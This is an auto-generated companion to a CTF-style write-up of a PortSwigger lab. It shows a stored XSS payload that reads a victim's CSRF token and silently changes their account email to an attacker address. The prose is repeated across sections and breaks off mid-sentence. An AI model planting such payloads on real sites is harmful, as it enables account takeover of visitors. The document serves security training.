# Exploiting XSS to perform CSRF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-385C47729AF73D2C`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Cross-Site-Scripting/XSS-16/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Cross-Site-Scripting/XSS-16/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting XSS to perform CSRF! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting XSS to perform CSRF! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Exploiting XSS to perform CSRF and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Home page: Login as user wiener: In here, we can update our email. Let's update it and intercept the request via Burp Suite: When we click the Update email button, it'll send a POST request to /my-account/change-email, with parameter email and csrf. Also, in the home page, we can view other posts: And we can leave some comments. Let's try to inject some JavaScript code via XSS: This will pop up an alert box with our CSRF token. We indeed can inject any JavaScript code, and the CSRF token is the

Documented artifact:

    window.onload = function (){
        alert(document.getElementsByName("csrf")[0].value)
    };

### exploitation: Exploitation (command 2)

Home page: Login as user wiener: In here, we can update our email. Let's update it and intercept the request via Burp Suite: When we click the Update email button, it'll send a POST request to /my-account/change-email, with parameter email and csrf. Also, in the home page, we can view other posts: And we can leave some comments. Let's try to inject some JavaScript code via XSS: This will pop up an alert box with our CSRF token. We indeed can inject any JavaScript code, and the CSRF token is the

Documented artifact:

    // Wait the window is fully loaded, otherwise the CSRF token will be empty
    window.onload = function (){
        // Fetch victim's CSRF token
        var csrfToken = document.getElementsByName("csrf")[0].value;
        var email = 'attacker@malicious.com';

        // Construct the require POST parameters
        var data = 'email=' + email + '&';
        data += 'csrf=' + csrfToken;

        // Change victim's email upon visit via CSRF attack
        fetch('https://0a92003a03004453c02cccab008d0098.web-security-academy.net/my-account/change-email',
            {
                method: 'POST',
                mode: 'no-cors',
                body: data
            }
        )
    };

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Cross-Site-Scripting/XSS-16/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Cross-Site-Scripting/XSS-16/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
